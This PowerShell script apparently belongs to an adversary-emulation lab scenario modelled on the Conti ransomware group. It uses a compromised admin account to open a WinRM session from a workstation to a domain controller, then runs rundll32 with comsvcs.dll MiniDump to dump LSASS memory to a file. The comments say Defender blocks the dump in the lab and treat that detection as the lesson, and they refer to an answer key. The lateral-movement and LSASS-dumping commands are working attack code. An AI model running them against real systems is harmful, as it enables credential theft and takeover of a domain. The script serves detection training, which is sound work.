<#
.SYNOPSIS
    Scenario 06 (Conti) - manual fallback for the Lateral Movement phase: the
    win10-2 -> DC hop, done over native WinRM instead of PurpleSharp's T1047 WMI.

.DESCRIPTION
    The playbook's Lateral Movement block (T1047) does a WMI remote exec from
    win10-2 to the DC. PurpleSharp's remote-to-DC path can be unreliable, so run
    this from win10-2 (as the compromised admin) to reproduce the DC pivot by
    hand. It opens a PowerShell Remoting session to the DC and, inside it, tries
    to dump LSASS with the signed, built-in comsvcs.dll - the "reaching the
    crown jewels" endgame of the chain.

    On a stock Server 2025 DC with Defender on, the dump does NOT succeed:
    Defender flags the comsvcs MiniDump as HackTool:Win32/DumpLsass.H and removes
    it. That blocked outcome is the lesson - the Defender detection on the DC is
    the credential-access signal, not a successful dump.

    This is the same technique as scenario 5; see that scenario's answer key for
    the full telemetry breakdown. No real credentials leave the lab.

.NOTES
    If Test-WSMan fails against the DC, enable remoting on the DC (elevated):
        Enable-PSRemoting -Force
#>

param(
    # The DC to pivot to.
    [string]$ComputerName = 'DC01',

    # The compromised admin account (must be admin on the DC).
    [string]$Credential = 'lab\labadmin'
)

$cred = Get-Credential $Credential          # prompts for the password

# Lateral movement: open a remote session on the DC and run in it
Invoke-Command -ComputerName $ComputerName -Credential $cred -ScriptBlock {
    whoami
    hostname
    # Credential access on the DC: dump LSASS with the signed, built-in comsvcs.dll
    $lsassPid = (Get-Process lsass).Id
    rundll32 C:\Windows\System32\comsvcs.dll MiniDump $lsassPid C:\Windows\Temp\lsass.dmp full
}
